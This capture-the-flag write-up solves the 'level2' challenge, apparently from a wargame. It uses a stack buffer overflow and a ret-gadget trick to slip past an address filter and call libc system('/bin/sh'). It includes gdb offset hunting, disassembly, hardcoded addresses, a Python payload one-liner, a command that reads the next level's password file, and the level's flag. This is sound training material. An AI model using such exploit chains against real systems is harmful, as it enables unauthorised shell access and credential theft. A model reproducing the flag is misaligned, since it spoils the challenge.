# Intro

This guide describes the process used to exploit a buffer overflow vulnerability in the `level2` executable. The procedure relies on Return-Oriented Programming (ROP) techniques to bypass a custom security filter and redirect execution flow into `libc`.

The objective is to execute `system("/bin/sh")` and obtain shell access.

# Exploit

The `level2` challenge is solved through a stack-based buffer overflow combined with a Return-Oriented Programming (ROP) bypass.

Unlike previous levels, the binary contains a protection mechanism that prevents direct jumps to memory addresses beginning with `0xb`.

Because `libc` functions such as `system()` reside inside the `0xb...` memory range, a standard ret2libc attack is blocked.

To bypass this restriction, execution is first redirected to a `ret` instruction located inside the executable itself. The `ret` instruction then redirects execution to `system()` after the security check has already passed.

---

# Type of Exploit

## Return-Oriented Programming (ROP)

The vulnerability exploited in this challenge is a stack-based buffer overflow allowing execution flow manipulation through stack corruption.

The binary allows overwriting of:

- local stack variables
- the saved Frame Pointer (`EBP`)
- the saved Return Address (`EIP`)

A ROP gadget is used to bypass the binary's address validation filter.

---

# Step by step

## Step 0 – Determine the Buffer Offset

The exact distance between the beginning of the user-controlled buffer and the saved Return Address (`EIP`) must be identified.

This offset may be calculated through:

- disassembly analysis
- debugger inspection

With `gdb` we need to run

```bash
gdb ./level2
```

and inside the debugger

```bash
run <<< $(python -c 'print("A"*80 + "BBBB")')
```

where 80 is an arbitraty number. The aim is to see when the buffer overflows. So we can start with a lower number here and slowly raise it until we reached the buffer size. 

When after executing the command 

```bash
info registers
```

the value `eip            0x8048542	0x8048542 <main+3>` is visible, the buffer was not yet overwritten. With the multiple `A`'s with 4 times `B` in the input we want to see something like 

```bash
ebp            0x41414141	0x41414141
[...]
eip            0x42424242	0x42424242
```

`41` indicates the `A`'s and `42` the `B`'s of the input. The buffer has a length of 72 bytes, the ebp of 4 bytes and the eip also of 4 bytes.

For this binary, the offset to the instruction pointer is determined to be:

```text
80 bytes
```
This will overwrite the buffer and ebp. Our next goal is now to identify the address that we want to overwrite eip with.

---

## Step 1 – Analyze the Security Filter

Look at disassembly to find the protective filter.

```bash
objdump -d level2
```

In disassemby of function `<p>` we find:

```bash
 80484ed:	e8 ce fe ff ff       	call   80483c0 <gets@plt>
 80484f2:	8b 45 04             	mov    0x4(%ebp),%eax
 80484f5:	89 45 f4             	mov    %eax,-0xc(%ebp)
 80484f8:	8b 45 f4             	mov    -0xc(%ebp),%eax
 80484fb:	25 00 00 00 b0       	and    $0xb0000000,%eax
 8048500:	3d 00 00 00 b0       	cmp    $0xb0000000,%eax
 8048505:	75 20                	jne    8048527 <p+0x53>
 8048507:	b8 20 86 04 08       	mov    $0x8048620,%eax
 804850c:	8b 55 f4             	mov    -0xc(%ebp),%edx
 804850f:	89 54 24 04          	mov    %edx,0x4(%esp)
 8048513:	89 04 24             	mov    %eax,(%esp)
 8048516:	e8 85 fe ff ff       	call   80483a0 <printf@plt>
 804851b:	c7 04 24 01 00 00 00 	movl   $0x1,(%esp)
 8048522:	e8 a9 fe ff ff       	call   80483d0 <_exit@plt>
```

The executable validates the overwritten return address before execution continues.

The protection logic behaves similarly to:

```c
if ((ret_address & 0xb0000000) == 0xb0000000)
{
    printf("(%p)\n", ret_address);
    exit(1);
}
```

This prevents direct jumps into memory regions beginning with:

```text
0xb...
```

Because `libc` resides in this range, direct execution of `system()` is blocked.


---

## Step 2 – Locate a Valid `ret` Gadget

A `ret` instruction located inside the executable itself must be identified.

Because executable code resides in the `0x08...` memory range, it passes the security filter.

We can find one in the end of `<p>` function using the same disassembly:

```bash
 804853d:	c9                   	leave  
 804853e:	c3                   	ret 
```

The selected gadget address is:

```text
0x0804853e
```

This gadget acts as a trampoline that redirects execution after the validation check succeeds.

---

## Step 3 – Locate the Address of `system()`

The address of the `system()` function inside `libc` must be identified.

Address used:

```text
0xb7e6b060
```

This function will execute shell commands.

---

## Step 4 – Locate the `"/bin/sh"` String

A valid pointer to the `"/bin/sh"` string must be supplied as the first argument to `system()`.

Address used:

```text
0xb7f8cc58
```

---

## Step 5 – Convert Addresses to Little-Endian Format

Because the binary is compiled for the `elf32-i386` architecture, all memory addresses must be written in little-endian byte order.

| Address | Little-Endian Representation |
|---|---|
| `0x0804853e` | `\x3e\x85\x04\x08` |
| `0xb7e6b060` | `\x60\xb0\xe6\xb7` |
| `0xb7f8cc58` | `\x58\xcc\xf8\xb7` |

---

## Step 6 – Construct the Payload

The exploit payload must be carefully aligned so that execution flow continues correctly after the ROP gadget executes.

Payload structure:

| Offset | Content | Description |
|---|---|---|
| `0 - 79` | `"A" * 80` | Buffer padding |
| `80 - 83` | `0x0804853e` | Overwritten EIP (`ret` gadget) |
| `84 - 87` | `0xb7e6b060` | Address of `system()` |
| `88 - 91` | `"JUNK"` | Fake return address |
| `92 - 95` | `0xb7f8cc58` | Pointer to `"/bin/sh"` |

---

## Step 7 – Execute the Exploit Payload

The payload may be generated using Python and piped into the executable. The payload overflows a Stack.

Example command:

```bash
(python -c 'import struct, sys; \
ret = struct.pack("<I", 0x0804853e); \
sys_addr = struct.pack("<I", 0xb7e6b060); \
sh_ptr = struct.pack("<I", 0xb7f8cc58); \
payload = "A"*80 + ret + sys_addr + "JUNK" + sh_ptr; \
sys.stdout.write(payload)'; cat) | ./level2
```

---

### Payload Breakdown

| Component | Purpose |
|---|---|
| `"A"*80` | Reaches the saved EIP |
| `ret` gadget | Bypasses the address filter |
| `system()` | Executes shell commands |
| `"JUNK"` | Placeholder return address |
| `"/bin/sh"` pointer | Argument passed to `system()` |

---

### Stack Layout Before Overflow

```text
| Buffer              |
| Saved EBP           |
| Saved Return Address|
```

---

### Stack Layout After Overflow

```text
| AAAAAAAAAAAAAAAA... |
| Overwritten EBP     |
| 0x0804853e          |
| 0xb7e6b060          |
| JUNK                |
| 0xb7f8cc58          |
```

## Step 8 – Retrieve the Password

After successful exploitation, an interactive shell is spawned.

The password for the next level may then be retrieved.

Example command:

```bash
cat /home/user/.pass
```

# Why the Exploit Works

The exploit succeeds because:

- the program does not validate input length
- stack memory corruption is possible
- execution flow can be redirected
- the security filter validates only the first jump
- the ROP gadget performs an additional uncontrolled jump

The protection mechanism fails because it does not account for chained execution through ROP instructions.

# Pass

```text
492deb0e7d14c4b5695173cca843c4384fe52d0857c2b0718e1a521a4d33ec02
```


